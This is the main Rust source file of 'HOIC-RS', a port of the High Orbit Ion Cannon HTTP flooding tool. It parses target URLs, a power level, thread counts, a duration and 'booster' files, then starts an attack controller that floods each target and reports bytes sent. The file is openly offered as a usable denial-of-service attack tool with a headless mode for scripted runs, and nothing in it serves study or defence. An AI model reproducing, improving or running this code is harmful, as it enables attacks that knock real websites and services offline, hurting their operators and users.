#![windows_subsystem = "windows"]

mod booster;
mod engine;
mod functions;
mod gui;
mod win32;

use std::io::Write;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use booster::Booster;
use engine::{AttackController, TargetSpec};

fn print_usage() {
    let usage = r#"HOIC-RS 2.1.003 - High Orbit Ion Cannon (unified 64-bit Rust port)

GUI mode:
  hoic-rs

Headless CLI mode (--headless / --cli):
  hoic-rs --headless --url <http://host:port/path> [--url ...]
           [--power low|medium|high] [--threads <n>] [--booster <file.hoic>]
           [--time <seconds>] [--output <file.json>] [--quiet]

  --list-boosters   print discovered .hoic booster files and exit
  --help            show this help

Boosters are resolved from the executable directory, the current directory
and a boosters/ subdirectory. GenericBoost.hoic is embedded as a fallback.
"#;
    let _ = std::io::stderr().write_all(usage.as_bytes());
}

fn parse_power(s: &str) -> i32 {
    match s.trim().to_ascii_lowercase().as_str() {
        "low" | "0" => 0,
        "medium" | "med" | "1" => 1,
        "high" | "2" => 2,
        _ => 0,
    }
}

fn parse_booster_arg(spec: &str) -> Option<Booster> {
    let trimmed = spec.trim();
    if trimmed.is_empty() {
        return None;
    }
    let p = std::path::Path::new(trimmed);
    if p.is_file() {
        if let Ok(text) = std::fs::read_to_string(p) {
            let name = p
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(trimmed)
                .to_string();
            return Some(Booster::parse(&name, &text));
        }
    }
    gui::load_booster(trimmed)
}

fn run_headless(args: &[String]) -> i32 {
    let mut urls: Vec<String> = Vec::new();
    let mut power = 0i32;
    let mut threads: usize = 2;
    let mut booster_arg = String::new();
    let mut time_secs: u64 = 10;
    let mut quiet = false;
    let mut output_path: Option<String> = None;
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        let low = a.to_ascii_lowercase();
        let next = |i: &mut usize| -> String {
            *i += 1;
            args.get(*i).cloned().unwrap_or_default()
        };
        match low.as_str() {
            "--url" | "-u" => {
                let v = next(&mut i);
                if !v.is_empty() {
                    urls.push(v);
                }
            }
            "--power" | "-p" => power = parse_power(&next(&mut i)),
            "--threads" | "-t" => {
                threads = next(&mut i).parse::<usize>().unwrap_or(2).clamp(1, 512);
            }
            "--booster" | "-b" => booster_arg = next(&mut i),
            "--time" | "-d" => {
                time_secs = next(&mut i).parse::<u64>().unwrap_or(10).max(1);
            }
            "--output" | "-o" => output_path = Some(next(&mut i)),
            "--quiet" | "-q" => quiet = true,
            "--headless" | "--cli" => {}
            _ => {
                if a.starts_with("http://") || a.starts_with("https://") {
                    urls.push(a.to_string());
                }
            }
        }
        i += 1;
    }
    if urls.is_empty() {
        let _ = std::io::stderr().write_all(b"error: at least one --url is required in headless mode\n");
        return 2;
    }
    let boosters: Vec<Option<Booster>> = urls.iter().map(|_| parse_booster_arg(&booster_arg)).collect();
    let specs: Vec<TargetSpec> = urls
        .iter()
        .map(|u| TargetSpec {
            url: u.clone(),
            power,
            booster: booster_arg.clone(),
        })
        .collect();
    let total = Arc::new(AtomicU64::new(0));
    let mut attack = AttackController::start(specs, boosters, threads, total.clone());
    let started = Instant::now();
    let dur = Duration::from_secs(time_secs);
    let mut last_print = Instant::now() - Duration::from_secs(1);
    while started.elapsed() < dur {
        std::thread::sleep(Duration::from_millis(100));
        if !quiet && last_print.elapsed() >= Duration::from_secs(1) {
            last_print = Instant::now();
            let _ = std::io::stdout().write_all(
                format!(
                    "\r[{:>4}s] targets={} threads={} bytes_sent={}",
                    started.elapsed().as_secs(),
                    urls.len(),
                    threads,
                    total.load(Ordering::Relaxed)
                )
                .as_bytes(),
            );
            let _ = std::io::stdout().flush();
        }
    }
    attack.stop();
    let bytes = total.load(Ordering::Relaxed);
    if !quiet {
        let _ = std::io::stdout().write_all(
            format!(
                "\nDone in {:.2}s: targets={} threads={} bytes_sent={}\n",
                started.elapsed().as_secs_f64(),
                urls.len(),
                threads,
                bytes
            )
            .as_bytes(),
        );
    }
    let summary = format!(
        "{{\"targets\":{},\"threads\":{},\"power\":\"{}\",\"duration_ms\":{},\"bytes_sent\":{}}}",
        urls.len(),
        threads,
        match power {
            0 => "low",
            1 => "medium",
            _ => "high",
        },
        dur.as_millis(),
        bytes
    );
    if let Some(path) = output_path {
        let _ = std::fs::write(path, &summary);
    }
    if let Ok(path) = std::env::var("HOIC_OUTPUT") {
        let _ = std::fs::write(path, &summary);
    }
    0
}

fn main() {
    let args: Vec<String> = std::env::args().skip(1).collect();
    let headless = args
        .iter()
        .any(|a| a.eq_ignore_ascii_case("--headless") || a.eq_ignore_ascii_case("--cli"));
    let help = args
        .iter()
        .any(|a| a.eq_ignore_ascii_case("--help") || a.eq_ignore_ascii_case("-h") || a == "/?");
    if headless || help {
        unsafe {
            win32::AttachConsole(0xFFFF_FFFF);
        }
    }
    if help {
        print_usage();
        return;
    }
    if args.iter().any(|a| a.eq_ignore_ascii_case("--list-boosters")) {
        for b in gui::discover_boosters() {
            println!("{}", b);
        }
        return;
    }
    if headless {
        std::process::exit(run_headless(&args));
    }
    gui::run();
}
